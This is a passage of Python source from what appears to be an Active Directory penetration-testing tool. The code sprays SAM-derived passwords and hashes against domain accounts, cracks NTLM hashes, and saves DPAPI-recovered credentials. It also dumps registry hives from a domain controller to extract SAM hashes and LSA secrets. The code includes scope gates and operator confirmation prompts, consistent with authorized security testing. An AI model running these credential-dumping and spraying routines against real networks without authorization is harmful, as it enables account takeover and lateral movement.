            # Blank-password account: exclude the empty-string NTLM hash from
            # SAM -> Domain reuse so it is never offered or pre-selected for
            # domain spraying.
            continue
        key = credential.lower()
        bucket = grouped.setdefault(
            key,
            {
                "credential": credential,
                "accounts": [],
                "source_hostnames": set(),
                "credential_type": (
                    "Password (cracked)"
                    if bool(item.get("credential_was_cracked"))
                    else "Hash"
                    if _is_hash_credential(shell, credential)
                    else "Password"
                ),
            },
        )
        accounts = bucket.get("accounts")
        if isinstance(accounts, list):
            accounts.append(f"{username} (RID {rid})")
        source_hostnames = bucket.get("source_hostnames")
        if isinstance(source_hostnames, set):
            source_values = item.get("source_hostnames")
            if isinstance(source_values, list):
                for host_value in source_values:
                    host_clean = str(host_value).strip()
                    if host_clean:
                        source_hostnames.add(host_clean)

    if not grouped:
        return
    if not gate_domain_reuse(shell):
        return

    marked_domain = mark_sensitive(domain, "domain")
    total = len(grouped)
    hash_count = sum(
        1
        for value in grouped.values()
        if _is_hash_credential(shell, str(value["credential"]))
    )
    password_count = total - hash_count
    if not _prompt_events.ask_as("dumps.run_optional_domain_account_reuse_validation", confirm_operation)(
        operation_name="Domain Reuse Validation",
        description=(
            "Tests whether SAM-derived credentials are also valid for domain users "
            "using native password spraying where supported."
        ),
        context={
            "Domain": marked_domain,
            "Source Scope": source_scope,
            "Credential Variants": str(total),
            "Password Variants": str(password_count),
            "Hash Variants": str(hash_count),
        },
        default=True,
        icon="🎯",
        show_panel=True,
    ):
        print_info(
            f"Skipped SAM-to-domain reuse validation for {marked_domain} by user choice."
        )
        return

    rows: list[dict[str, Any]] = []
    for value in grouped.values():
        credential = str(value.get("credential") or "").strip()
        accounts = value.get("accounts")
        account_values = (
            sorted(str(account).strip() for account in accounts if str(account).strip())
            if isinstance(accounts, list)
            else []
        )
        rows.append(
            {
                "Accounts": ", ".join(
                    mark_sensitive(account, "user") for account in account_values[:3]
                )
                + (
                    f" (+{len(account_values) - 3} more)"
                    if len(account_values) > 3
                    else ""
                ),
                "Credential Type": str(value.get("credential_type") or "-"),
                "Credential": mark_sensitive(credential, "password"),
            }
        )
    if rows:
        print_info_table(
            rows,
            ["Accounts", "Credential Type", "Credential"],
            title="SAM -> Domain Reuse Candidates",
        )

    selection = select_domain_reuse_candidates_for_validation(
        shell,
        domain=domain,
        candidates=[
            DomainReuseValidationCandidate(
                credential=str(value.get("credential") or "").strip(),
                credential_type=str(value.get("credential_type") or "-"),
                accounts=sorted(
                    str(account).strip()
                    for account in value.get("accounts", [])
                    if str(account).strip()
                ),
                source_hostnames=sorted(
                    str(host).strip()
                    for host in value.get("source_hostnames", set())
                    if str(host).strip()
                ),
            )
            for value in grouped.values()
            if str(value.get("credential") or "").strip()
        ],
        source_scope=source_scope,
    )
    if selection is None:
        return
    selected_candidates, eligibility = selection

    print_info(
        "Running SAM-to-domain reuse validation for "
        f"{len(selected_candidates)} selected credential variant(s) in {marked_domain}."
    )
    (
        result_rows,
        domain_results_by_credential,
        validated_domain_hits,
    ) = validate_selected_domain_reuse_candidates(
        shell,
        domain=domain,
        candidates=selected_candidates,
        eligibility=eligibility,
    )

    if result_rows:
        print_info_table(
            result_rows,
            [
                "Accounts",
                "Credential Type",
                "Credential",
                "Status",
                "Domain Hits",
                "Local->Domain Steps",
                "DomainPassReuse",
                "Outcome Summary",
            ],
            title="SAM -> Domain Reuse Validation Results",
        )
    _print_sam_reuse_combined_summary(
        shell=shell,
        domain=domain,
        grouped_candidates=grouped,
        domain_results_by_credential=domain_results_by_credential,
        local_validation_results=local_validation_results or [],
    )
    auth_state = str(shell.domains_data.get(domain, {}).get("auth", "")).strip().lower()
    if validated_domain_hits:
        # Stored and attributed in every state; on a compromised domain only the
        # attack-path offer is withheld (post-compromise validation owns it).
        handle_validated_domain_hits_followup(
            shell,
            domain=domain,
            hits=validated_domain_hits,
            discovery_label="validated",
            offer_routes=auth_state != "pwned",
        )


def _summarize_outcomes_for_table(
    outcomes: dict[str, int],
    *,
    limit: int = 3,
    excluded_codes: set[str] | None = None,
) -> str:
    """Render compact top-N outcome summary for UX tables."""
    if not outcomes:
        return "-"
    excluded = {str(code).upper() for code in (excluded_codes or set())}
    normalized: dict[str, int] = {}
    for raw_code, raw_count in outcomes.items():
        code = str(raw_code or "").strip().upper()
        if not code or code in excluded:
            continue
        normalized[code] = int(normalized.get(code, 0)) + int(raw_count or 0)
    if not normalized:
        return "-"
    ordered = sorted(normalized.items(), key=lambda item: (-item[1], item[0]))
    summary = ", ".join(f"{code}={count}" for code, count in ordered[:limit])
    if len(ordered) > limit:
        summary += f", +{len(ordered) - limit} more"
    return summary


def _build_local_results_by_credential(
    local_validation_results: list[dict[str, Any]],
) -> dict[str, dict[str, Any]]:
    """Aggregate local reuse validation result by credential value."""
    grouped: dict[str, dict[str, Any]] = {}
    for item in local_validation_results:
        if not isinstance(item, dict):
            continue
        credential = str(item.get("credential") or "").strip()
        if not credential:
            continue
        key = credential.lower()
        bucket = grouped.setdefault(
            key,
            {
                "status": "not_reused",
                "local_hits": 0,
                "outcomes": {},
            },
        )
        result_data = item.get("result")
        if not isinstance(result_data, dict):
            continue
        raw_status = str(result_data.get("status") or "").strip().lower()
        if raw_status not in {"reused", "no_reuse", "error"}:
            raw_status = "reused" if result_data.get("reuse_targets") else "no_reuse"
        if raw_status == "error":
            bucket["status"] = "error"
        elif raw_status == "reused" and str(bucket.get("status")) != "error":
            bucket["status"] = "reused"
        elif (
            str(bucket.get("status")) not in {"error", "reused"}
            and raw_status == "no_reuse"
        ):
            bucket["status"] = "not_reused"

        targets_raw = result_data.get("reuse_targets")
        targets = targets_raw if isinstance(targets_raw, list) else []
        bucket["local_hits"] = max(int(bucket.get("local_hits", 0)), len(targets))

        outcomes_raw = result_data.get("outcome_counts")
        outcomes = outcomes_raw if isinstance(outcomes_raw, dict) else {}
        merged_outcomes = bucket.get("outcomes")
        if not isinstance(merged_outcomes, dict):
            merged_outcomes = {}
            bucket["outcomes"] = merged_outcomes
        for code, count in outcomes.items():
            normalized_code = str(code).strip().upper()
            if not normalized_code:
                continue
            merged_outcomes[normalized_code] = int(
                merged_outcomes.get(normalized_code, 0)
            ) + int(count)

    return grouped


def _print_sam_reuse_combined_summary(
    *,
    shell: Any,
    domain: str,
    grouped_candidates: dict[str, dict[str, Any]],
    domain_results_by_credential: dict[str, dict[str, Any]],
    local_validation_results: list[dict[str, Any]],
) -> None:
    """Render one combined local+domain reuse summary per credential variant."""
    if not grouped_candidates:
        return
    local_results_by_credential = _build_local_results_by_credential(
        local_validation_results
    )
    rows_with_key: list[tuple[tuple[int, int, int, str], dict[str, Any]]] = []
    local_reused = 0
    domain_reused = 0
    both_reused = 0
    total_domain_steps = 0

    for key, candidate in sorted(grouped_candidates.items(), key=lambda item: item[0]):
        credential = str(candidate.get("credential") or "").strip()
        credential_type = str(candidate.get("credential_type") or "-")
        accounts_raw = candidate.get("accounts")
        accounts = (
            sorted(
                str(account).strip() for account in accounts_raw if str(account).strip()
            )
            if isinstance(accounts_raw, list)
            else []
        )
        accounts_label = ", ".join(
            mark_sensitive(account, "user") for account in accounts[:2]
        )
        if len(accounts) > 2:
            accounts_label += f" (+{len(accounts) - 2} more)"
        if not accounts_label:
            accounts_label = "-"

        local_info = local_results_by_credential.get(key, {})
        local_status_raw = str(local_info.get("status") or "not_reused")
        local_hits = int(local_info.get("local_hits", 0) or 0)
        if local_status_raw == "reused":
            local_status = "Reused"
            local_reused += 1
        elif local_status_raw == "error":
            local_status = "Error"
        else:
            local_status = "Not reused"

        local_outcomes_raw = local_info.get("outcomes")
        local_outcomes = (
            local_outcomes_raw if isinstance(local_outcomes_raw, dict) else {}
        )
        local_outcomes_label = _summarize_outcomes_for_table(
            local_outcomes,
            excluded_codes={"PWN3D"},
        )

        domain_info = domain_results_by_credential.get(key, {})
        domain_status_raw = str(domain_info.get("status") or "not_run").strip().lower()
        domain_hits_raw = domain_info.get("hits", 0)
        if isinstance(domain_hits_raw, list):
            domain_hits = len(
                [str(item).strip() for item in domain_hits_raw if str(item).strip()]
            )
        else:
            domain_hits = int(domain_hits_raw or 0)
        domain_graph_steps = int(domain_info.get("created_graph_steps", 0) or 0)
        total_domain_steps += domain_graph_steps
        if domain_status_raw == "success":
            domain_status = "Reused"
            domain_reused += 1
        elif domain_status_raw == "error":
            domain_status = "Error"
        elif domain_status_raw == "skipped":
            domain_status = "Skipped"
        elif domain_status_raw == "no_hits":
            domain_status = "Not reused"
        else:
            domain_status = "Not run"

        if local_status == "Reused" and domain_status == "Reused":
            both_reused += 1

        domain_outcomes_raw = domain_info.get("outcome_counts")
        if not isinstance(domain_outcomes_raw, dict):
            domain_outcomes_raw = domain_info.get("outcomes")
        domain_outcomes = (
            domain_outcomes_raw if isinstance(domain_outcomes_raw, dict) else {}
        )
        domain_outcomes_label = _summarize_outcomes_for_table(
            domain_outcomes,
            excluded_codes={"SUCCESS"},
        )

        impact_rank = 5
        if local_status == "Reused" and domain_status == "Reused":
            impact_rank = 0
        elif domain_status == "Reused":
            impact_rank = 1
        elif local_status == "Reused":
            impact_rank = 2
        elif local_status == "Error" or domain_status == "Error":
            impact_rank = 3
        elif domain_status == "Skipped":
            impact_rank = 4

        rows_with_key.append(
            (
                (impact_rank, -domain_hits, -local_hits, credential.lower()),
                {
                    "Accounts": accounts_label,
                    "Credential Type": credential_type,
                    "Credential": mark_sensitive(credential, "password"),
                    "Local Reuse": local_status,
                    "Local Hosts": local_hits,
                    "Domain Reuse": domain_status,
                    "Domain Hits": domain_hits,
                    "Domain Steps": domain_graph_steps,
                    "Local Outcomes": local_outcomes_label,
                    "Domain Outcomes": domain_outcomes_label,
                },
            )
        )

    if not rows_with_key:
        return
    rows = [row for _, row in sorted(rows_with_key, key=lambda item: item[0])]

    print_info_table(
        rows,
        [
            "Accounts",
            "Credential Type",
            "Credential",
            "Local Reuse",
            "Local Hosts",
            "Domain Reuse",
            "Domain Hits",
            "Domain Steps",
            "Local Outcomes",
            "Domain Outcomes",
        ],
        title="SAM Reuse Final Summary",
    )
    marked_domain = mark_sensitive(domain, "domain")
    print_panel(
        "\n".join(
            [
                "[bold]SAM Reuse Correlation Completed[/bold]",
                f"Domain: {marked_domain}",
                "",
                f"Credential variants analyzed: {len(rows)}",
                f"Local reuse confirmed: {local_reused}",
                f"Domain reuse confirmed: {domain_reused}",
                f"Confirmed in both scopes: {both_reused}",
                f"LocalCredToDomainReuse steps created: {total_domain_steps}",
            ]
        ),
        title="[bold magenta]SAM Reuse Correlation[/bold magenta]",
        border_style="magenta",
        expand=False,
    )


def _is_hash_credential(shell: Any, credential: str) -> bool:
    """Return True when credential value looks like an NTLM hash."""
    value = str(credential or "").strip()
    checker = getattr(shell, "is_hash", None)
    if callable(checker):
        try:
            return bool(checker(value))
        except Exception:  # noqa: BLE001
            return bool(re.fullmatch(r"[0-9a-fA-F]{32}", value))
    return bool(re.fullmatch(r"[0-9a-fA-F]{32}", value))


def _build_resolved_reuse_candidate_rows(
    *,
    shell: Any,
    candidates: list[dict[str, Any]],
) -> list[dict[str, Any]]:
    """Build candidate rows including resolved credential material."""
    rows_with_key: list[tuple[tuple[str, str, str], dict[str, Any]]] = []
    for item in candidates:
        if not isinstance(item, dict):
            continue
        username = str(item.get("username") or "").strip()
        rid = str(item.get("rid") or "-").strip() or "-"
        source_hosts = int(item.get("source_hosts", 0) or 0)
        credential = str(item.get("credential") or "").strip()
        if not username or not credential:
            continue
        is_hash = _is_hash_credential(shell, credential)
        was_cracked = bool(item.get("credential_was_cracked"))
        if is_hash:
            credential_type = "Hash"
        elif was_cracked:
            credential_type = "Password (cracked)"
        else:
            credential_type = "Password"

        row = {
            "User": mark_sensitive(username, "user"),
            "RID": rid,
            "Hosts": source_hosts,
            "Credential Type": credential_type,
            "Credential": mark_sensitive(credential, "password"),
            "Method": "Local-auth reuse validation",
        }
        rows_with_key.append(
            (
                (
                    username.lower(),
                    rid,
                    credential.lower(),
                ),
                row,
            )
        )

    return [row for _, row in sorted(rows_with_key, key=lambda item: item[0])]


def _resolve_reuse_candidate_credentials(
    *,
    shell: Any,
    candidates: list[dict[str, Any]],
) -> list[dict[str, Any]]:
    """Resolve candidate credentials before reuse validation (batch hash cracking)."""
    if not candidates:
        return []

    from adscan_internal.cli.creds import resolve_credential_pairs_for_batch

    resolved: list[dict[str, Any]] = []
    raw_pairs: list[tuple[str, str]] = []
    filtered_candidates: list[dict[str, Any]] = []
    for item in candidates:
        if not isinstance(item, dict):
            continue
        current = dict(item)
        username = str(current.get("username") or "").strip()
        credential = str(current.get("credential") or "").strip()
        if not username or not credential:
            continue
        if credential.lower() == _EMPTY_NTLM_HASH:
            # Blank-password account: the empty-string NTLM hash can only ever
            # match accounts that themselves have no password, so it is dropped
            # before reuse validation rather than wasting spray budget.
            print_info_debug(
                "[sam_reuse] Excluding blank-password candidate "
                f"{mark_sensitive(username, 'user')}: empty NTLM hash is "
                "not a usable credential."
            )
            continue
        filtered_candidates.append(current)
        raw_pairs.append((username, credential))

    resolved_pairs = resolve_credential_pairs_for_batch(
        shell,
        credentials=raw_pairs,
        skip_hash_cracking=False,
        skip_machine_accounts_cracking=True,
    )

    cracked_rows: list[dict[str, Any]] = []
    for current, (_resolved_user, resolved_credential) in zip(
        filtered_candidates, resolved_pairs
    ):
        original_credential = str(current.get("credential") or "").strip()
        was_cracked = original_credential != resolved_credential
        if was_cracked:
            username_clean = str(current.get("username") or "").strip()
            marked_user = mark_sensitive(username_clean, "user")
            print_info_debug(
                f"[sam_reuse] Using cracked password for reuse validation: {marked_user}"
            )
            cracked_rows.append(
                {
                    "User": marked_user,
                    "Original Hash": mark_sensitive(original_credential, "password"),
                    "Cracked Password": mark_sensitive(resolved_credential, "password"),
                }
            )
        current["original_credential"] = original_credential
        current["credential_was_cracked"] = was_cracked
        current["credential"] = resolved_credential
        resolved.append(current)

    if cracked_rows:
        print_info_table(
            cracked_rows,
            ["User", "Original Hash", "Cracked Password"],
            title="Cracked Local Reuse Credentials",
        )
    return resolved


def _summarize_reuse_targets_for_table(
    targets: list[dict[str, str]],
    *,
    max_hosts: int = 4,
) -> str:
    """Return compact host summary for reuse validation table rows."""
    host_values: list[str] = []
    seen: set[str] = set()
    for item in targets:
        if not isinstance(item, dict):
            continue
        host = str(item.get("hostname") or item.get("target") or "").strip()
        if not host:
            continue
        key = host.lower()
        if key in seen:
            continue
        seen.add(key)
        host_values.append(host)

    if not host_values:
        return "-"
    visible = host_values[:max_hosts]
    visible_marked = [mark_sensitive(value, "hostname") for value in visible]
    if len(host_values) > max_hosts:
        remaining = len(host_values) - max_hosts
        return f"{', '.join(visible_marked)} (+{remaining} more)"
    return ", ".join(visible_marked)


def _print_local_reuse_validation_summary(
    *,
    domain: str,
    results: list[dict[str, Any]],
    title: str,
) -> None:
    """Render final premium summary for local credential reuse validation batch."""
    if not results:
        return

    status_weight = {"reused": 0, "no_reuse": 1, "error": 2}
    rows_with_key: list[tuple[tuple[int, str], dict[str, Any]]] = []
    reused_count = 0
    no_reuse_count = 0
    error_count = 0
    total_edges = 0

    for item in results:
        if not isinstance(item, dict):
            continue
        username = str(item.get("username") or "").strip()
        rid = str(item.get("rid") or "-").strip() or "-"
        source_hosts = int(item.get("source_hosts", 0) or 0)
        result_data = item.get("result")
        if not isinstance(result_data, dict):
            result_data = {}
        credential_type_raw = (
            str(result_data.get("credential_type") or "").strip().lower()
        )
        if credential_type_raw == "hash":
            credential_type = "Hash"
        elif credential_type_raw == "password":
            credential_type = "Password"
        else:
            credential_type = "Unknown"
        raw_status = str(result_data.get("status") or "").strip().lower()
        if raw_status not in {"reused", "no_reuse", "error"}:
            raw_status = "reused" if result_data.get("reuse_targets") else "no_reuse"
        if raw_status == "reused":
            reused_count += 1
        elif raw_status == "error":
            error_count += 1
        else:
            no_reuse_count += 1

        targets = result_data.get("reuse_targets")
        targets_list = targets if isinstance(targets, list) else []
        host_count = len(targets_list)
        hosts_label = _summarize_reuse_targets_for_table(targets_list)
        created_edges = int(result_data.get("created_edges", 0) or 0)
        total_edges += created_edges

        if raw_status == "reused":
            status_label = "Reused"
        elif raw_status == "error":
            status_label = "Error"
        else:
            status_label = "Not reused"

        notes = "-"
        outcome_counts_raw = result_data.get("outcome_counts")
        outcome_counts = (
            outcome_counts_raw if isinstance(outcome_counts_raw, dict) else {}
        )
        filtered_outcomes = {
            str(code): int(count)
            for code, count in outcome_counts.items()
            if str(code).upper() != "PWN3D"
        }
        filtered_summary = ""
        if filtered_outcomes:
            ordered_outcomes = sorted(
                filtered_outcomes.items(),
                key=lambda item: (-int(item[1]), str(item[0])),
            )
            filtered_summary = ", ".join(
                f"{code}={count}" for code, count in ordered_outcomes[:3]
            )
            if len(ordered_outcomes) > 3:
                filtered_summary += f", +{len(ordered_outcomes) - 3} more"
        if raw_status == "error":
            error_text = str(result_data.get("error") or "").strip()
            notes = error_text[:90] if error_text else "Validation error"
        elif raw_status == "reused" and created_edges > 0:
            notes = f"{created_edges} LocalAdminPassReuse step(s)"
        if filtered_summary:
            if notes == "-":
                notes = f"Filtered: {filtered_summary}"
            else:
                notes = f"{notes} | Filtered: {filtered_summary}"

        rows_with_key.append(
            (
                (status_weight.get(raw_status, 9), username.lower()),
                {
                    "Credential": mark_sensitive(username or "-", "user"),
                    "Credential Type": credential_type,
                    "RID": rid,
                    "Source Hosts": source_hosts,
                    "Status": status_label,
                    "Reused Hosts": host_count,
                    "Targets": hosts_label,
                    "Notes": notes,
                },
            )
        )

    if not rows_with_key:
        return

    rows = [row for _, row in sorted(rows_with_key, key=lambda item: item[0])]
    print_info_table(
        rows,
        [
            "Credential",
            "Credential Type",
            "RID",
            "Source Hosts",
            "Status",
            "Reused Hosts",
            "Targets",
            "Notes",
        ],
        title=title,
    )

    marked_domain = mark_sensitive(domain, "domain")
    print_panel(
        "\n".join(
            [
                "[bold]Local Credential Reuse Validation Completed[/bold]",
                f"Domain: {marked_domain}",
                "",
                f"Credentials validated: {len(rows)}",
                f"Reused credentials: {reused_count}",
                f"Not reused: {no_reuse_count}",
                f"Errors: {error_count}",
                f"LocalAdminPassReuse steps created: {total_edges}",
            ]
        ),
        title="[bold magenta]Reuse Validation Result[/bold magenta]",
        border_style="magenta",
        expand=False,
    )


def _normalize_sam_rid(value: str | None) -> str:
    """Return a normalized RID string from SAM dump output."""
    return str(value or "").strip()


def _should_include_for_reuse_validation(
    *,
    username: str,
    rid: str,
    nt_hash: str,
) -> tuple[bool, str]:
    """Return inclusion decision and reason for local credential reuse validation."""
    username_clean = str(username or "").strip().lower()
    rid_clean = _normalize_sam_rid(rid)
    nt_hash_clean = str(nt_hash or "").strip().lower()
    if not username_clean:
        return False, "empty_username"
    if username_clean.endswith("$"):
        return False, "machine_account"
    # Well-known local accounts that are disabled/non-operational by default.
    if username_clean in _SAM_REUSE_EXCLUDED_USERNAMES:
        return False, "disabled_builtin_account"
    if rid_clean in _SAM_REUSE_EXCLUDED_RIDS:
        return False, "disabled_builtin_rid"
    if nt_hash_clean == _EMPTY_NTLM_HASH:
        return False, "empty_hash"
    if not re.fullmatch(r"[a-f0-9]{32}", nt_hash_clean):
        return False, "invalid_hash"
    return True, "eligible"


def _should_include_plaintext_sam_account(
    *,
    username: str,
) -> tuple[bool, str]:
    """Return inclusion decision for plaintext SAM account records."""
    username_clean = str(username or "").strip().lower()
    if not username_clean:
        return False, "empty_username"
    if username_clean.endswith("$"):
        return False, "machine_account"
    if username_clean in _SAM_REUSE_EXCLUDED_USERNAMES:
        return False, "disabled_builtin_account"
    return True, "eligible"


def _build_dump_source_steps(
    *,
    domain: str,
    dump_kind: str,
    host: str | None,
    auth_username: str | None = None,
    credential_username: str | None = None,
    secret: str | None = None,
    source_protocol: str | None = None,
) -> list[object]:
    """Build credential provenance steps for dump-derived credentials."""
    from adscan_internal.principal_utils import normalize_machine_account
    from adscan_internal.services.attack_graph_service import (
        CredentialSourceStep,
        resolve_entry_label_for_auth,
    )

    dump_key = str(dump_kind or "").strip().upper()
    # DumpSAM provenance is intentionally disabled for now because SAM output
    # can map local accounts to ambiguous domain identities.
    if dump_key == "SAM":
        return []
    relation = f"Dump{dump_key}"
    edge_type = f"dump_{dump_key.lower()}"

    notes = {
        "source": "credential_dump",
        "dump_type": dump_key,
    }
    entry_label: str
    host_clean = str(host or "").strip()
    if host_clean and host_clean.lower() != "all":
        machine_sam = normalize_machine_account(host_clean)
        if machine_sam:
            entry_label = machine_sam.upper()
            notes["entry_kind"] = "computer"
        else:
            entry_label = resolve_entry_label_for_auth(auth_username)
    else:
        entry_label = resolve_entry_label_for_auth(auth_username)
    if host_clean:
        notes["target_host"] = host_clean
    if auth_username:
        notes["auth_username"] = str(auth_username).strip()
    if credential_username:
        notes["credential_username"] = str(credential_username).strip()
    if str(secret or "").strip():
        notes["secret"] = str(secret).strip()
    if str(source_protocol or "").strip():
        notes["source_protocol"] = str(source_protocol).strip().lower()

    # Avoid self-loop provenance edges for machine accounts dumped from themselves
    # (e.g., BRAAVOS$ -> DumpLSA -> BRAAVOS$), which add noise without new context.
    if notes.get("entry_kind") == "computer" and credential_username:
        credential_machine = normalize_machine_account(str(credential_username))
        entry_machine = normalize_machine_account(str(entry_label))
        if credential_machine and credential_machine.lower() == entry_machine.lower():
            return []

    return [
        CredentialSourceStep(
            relation=relation,
            edge_type=edge_type,
            entry_label=entry_label,
            notes=notes,
        )
    ]


def process_dpapi_output(
    shell: Any,
    *,
    output: str,
    domain: str,
    host: str,
    auth_username: str | None = None,
    source_protocol: str = "smb",
    prompt_confirmation: bool = True,
) -> dict[str, Any]:
    """Process parsed DPAPI credentials and persist them with provenance."""
    bulk_mode = _is_bulk_dump_target(host)
    bulk_summary: dict[str, dict[str, Any]] = {}
    bulk_credentials: dict[tuple[str, str, bool], dict[str, Any]] = {}
    processed_creds: set[tuple[str, str, str]] = set()

    for entry in _extract_dpapi_credentials_with_hosts(output):
        username = str(entry.username or "").strip().replace("\x00", "")
        password = str(entry.password or "").strip().replace("\x00", "")
        if not username or not password or username.endswith("$"):
            continue

        step_host = _resolve_step_host(parsed_host=entry.host, requested_host=host)
        credential_domain = (
            str(entry.domain or domain).strip().rstrip(".").lower()
            or str(domain).strip().rstrip(".").lower()
        )
        dedupe_key = (credential_domain.lower(), username.lower(), password)
        if dedupe_key in processed_creds:
            if bulk_mode:
                _record_bulk_finding(
                    bulk_summary,
                    host=step_host,
                    username=username,
                    is_hash=False,
                )
                _record_bulk_credential(
                    bulk_credentials,
                    username=username,
                    credential=password,
                    is_hash=False,
                    host=step_host,
                )
            continue

        marked_username = mark_sensitive(username, "user")
        marked_password = mark_sensitive(password, "password")
        marked_host = mark_sensitive(step_host or "unknown host", "hostname")

        print_success(f"Credential found on {marked_host}:")
        print_warning(f"   User: {marked_username}")
        print_warning(f"   Password: {marked_password}")

        should_save = True
        if prompt_confirmation:
            should_save = _prompt_events.ask_as("dumps.process_dpapi_output", Confirm.ask)(
                f"Is this credential correct? User: {marked_username}, Password: {marked_password}",
                default=True,
            )

        if not should_save:
            print_warning("Credential discarded")
            continue

        if bulk_mode:
            _record_bulk_finding(
                bulk_summary,
                host=step_host,
                username=username,
                is_hash=False,
            )
            _record_bulk_credential(
                bulk_credentials,
                username=username,
                credential=password,
                is_hash=False,
                host=step_host,
            )
        else:
            shell.add_credential(
                credential_domain,
                username,
                password,
                source_steps=_build_dump_source_steps(
                    domain=credential_domain,
                    dump_kind="DPAPI",
                    host=step_host,
                    auth_username=auth_username,
                    credential_username=username,
                    secret=password,
                    source_protocol=source_protocol,
                ),
                credential_origin="dpapi",
            )
        print_success(f"Credential saved for {marked_username}")
        processed_creds.add(dedupe_key)

    if bulk_mode:
        _persist_bulk_credentials(
            shell,
            domain=domain,
            dump_kind="DPAPI",
            auth_username=auth_username,
            credentials=bulk_credentials,
        )
        _print_bulk_summary(dump_kind="DPAPI", summary=bulk_summary)

    return {"count": len(processed_creds), "bulk_mode": bulk_mode}


def run_dump_registries(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
) -> None:
    """Dump SAM/SECURITY/SYSTEM registry hives from the PDC via native async RRP.

    Replaces the impacket reg.py subprocess + SMB share receiver approach.
    Uses NativeDumpService.backup_operator_dump() which opens the hives with
    REG_OPTION_BACKUP_RESTORE, downloads via ADMIN$, and parses in-process.
    No smbFolder, no impacket_scripts_dir dependency.
    """
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        gate_relation_runner,
    )

    # Scan policy (spec 2026-11-04 § 7.2 S6): refuse before any network I/O.
    if not gate_relation_runner(shell, "backupoperatorescalation"):
        return
    import tempfile
    from adscan_internal.services.async_bridge import run_async_sync
    from adscan_internal.services.exploitation.native_dump_service import (
        NativeDumpService,
    )
    from adscan_internal.services.exploitation.dump_display import (
        DumpDisplay,
        CredentialType,
    )
    from adscan_internal.services.smb_transport import SMBConfig

    pdc_ip: str = str(shell.domains_data.get(domain, {}).get("pdc") or "")
    pdc_hostname: str | None = shell.domains_data.get(domain, {}).get("pdc_hostname")

    if not pdc_ip:
        print_error("Registry dump requires a PDC IP. Run enumeration first.")
        return
    if not _dump_host_in_scope(shell, pdc_hostname or pdc_ip, domain, "Registry"):
        return

    marked_domain = mark_sensitive(domain, "domain")
    marked_pdc = mark_sensitive(pdc_ip, "ip")

    display = DumpDisplay()
    display.operation_header(
        "Registry Dump (native RRP)", pdc_hostname or pdc_ip, phases=2
    )
    display.phase_start(1, 2, f"Reading SAM / SECURITY / SYSTEM from {marked_pdc}")

    is_hash = len(password) == 32 and all(
        c in "0123456789abcdef" for c in password.lower()
    )
    smb_config = SMBConfig(
        target_ip=pdc_ip,
        target_hostname=pdc_hostname,
        domain=domain,
        auth_domain=domain,
        username=username,
        password=None if is_hash else password,
        nt_hash=password if is_hash else None,
        kdc_ip=pdc_ip,
        use_kerberos=False,
    )

    from adscan_internal.services.exploitation.native_dump_service import (
        derive_registry_posture_notes,
    )

    # Probe the host's endpoint posture BEFORE the dump — see the matching
    # comment in ``_native_execute_dump_sam``. One probe, three consumers.
    fp = run_async_sync(
        probe_endpoint_posture(
            smb_config,
            dump_label="SAM/SECURITY (Backup Operators)",
            host=pdc_hostname or pdc_ip,
            shell=shell,
        )
    )

    with tempfile.TemporaryDirectory(prefix="adscan-regdump-") as tmp:
        result = run_async_sync(
            NativeDumpService().backup_operator_dump(smb_config, workspace_dir=tmp)
        )

    # Stamp the defensive-posture context onto the BackupOperatorDump
    # attack-step edge, mirroring DumpLSA/DumpSAM exactly (derive + stamp,
    # best-effort). ``_update_active_attack_graph_step_status`` merges the
    # notes into the step details ONLY when that attack-step is active —
    # a no-op for a run outside an attack path (the REPL `dump_*` commands, or `adscan execute dump_*`).
    try:
        posture_notes = derive_registry_posture_notes(
            success=result.success,
            source_method=result.source_method,
            inline_retry_exhausted=result.inline_retry_exhausted,
            fp=fp,
        )
        updater = getattr(shell, "_update_active_attack_graph_step_status", None)
        if callable(updater):
            updater(
                domain=domain,
                status="success" if result.success else "attempted",
                notes=posture_notes,
            )
    except Exception as exc:  # noqa: BLE001 — posture stamping must never break the dump
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(f"[backup_operator_dump] posture-context stamp skipped: {exc}")
    # Record this attempt for the client's endpoint-defense section. Separate
    # from the edge stamp above, which is a no-op outside an attack path: this
    # covers the workbench and `adscan execute` runs too, which are exactly
    # where an operator tests one host against one product.
    try:
        record_attempt(
            shell,
            technique="BackupOperatorDump",
            domain=domain,
            host=pdc_hostname or pdc_ip,
            fp=fp,
            outcome=outcome_for(
                success=result.success,
                interrupted_every_retry=result.inline_retry_exhausted,
            ),
            source_method=result.source_method,
        )
        record_endpoint_defense_for_domain(shell, domain)
    except Exception as exc:  # noqa: BLE001 — a record must never break the dump
        telemetry.capture_exception(exc)
        print_exception(exception=exc)


    # Live operator heads-up: fires immediately at the moment of failure, so
    # the operator does not mistake endpoint interference for an ADscan bug.
    if result.inline_retry_exhausted:
        try:
            render_edr_interference_hint(
                dump_label="SAM/SECURITY (Backup Operators)", fp=fp, confirmed=True
            )
        except Exception as exc:  # noqa: BLE001 — a terminal hint must never break the dump
            telemetry.capture_exception(exc)
            print_exception(exception=exc)

    if not result.success:
        display.phase_error(f"Registry dump failed: {result.error or 'unknown'}")
        return

    from adscan_internal.cli.backup_operators_escalation import (
        _registry_read_outcome_line,
    )

    display.phase_success(
        _registry_read_outcome_line(
            result,
            sam_label=f"SAM: {len(result.sam_hashes)} accounts",
            lsa_label=f"LSA: {len(result.lsa_secrets)} secrets",
        )
    )

    display.phase_start(2, 2, "Streaming credentials")
    display.start_credential_stream(f"Registry  ·  {marked_domain}")

    _EMPTY = "31d6cfe0d16ae931b73c59d7e0c089c0"
    stored: list[tuple[str, str]] = []

    for sam in result.sam_hashes:
        if sam.nt_hash and sam.nt_hash != _EMPTY:
            display.stream_credential(CredentialType.SAM, sam.username, sam.nt_hash)
            stored.append((sam.username, sam.nt_hash))

    if result.machine_account_nt_hash:
        # The DC named itself during the dump; fall back to the workspace's
        # record of it only when that read did not answer.
        dc_short = str(result.computer_name or pdc_hostname or "DC").split(".")[0]
        dc_acct = f"{dc_short.upper()}$"
        display.stream_credential(
            CredentialType.LSA, dc_acct, result.machine_account_nt_hash, extras="[DC$]"
        )
        stored.append((dc_acct, result.machine_account_nt_hash))

    for secret in result.lsa_secrets:
        if secret.plaintext and secret.name not in ("$MACHINE.ACC",):
            display.stream_credential(
                CredentialType.LSA, secret.name, secret.plaintext[:32]
            )

    display.stop_credential_stream()
    display.summary(
        {
            CredentialType.SAM: len(result.sam_hashes),
            CredentialType.LSA: len(result.lsa_secrets),
        },
        total=len(stored),
        host=pdc_hostname or pdc_ip,
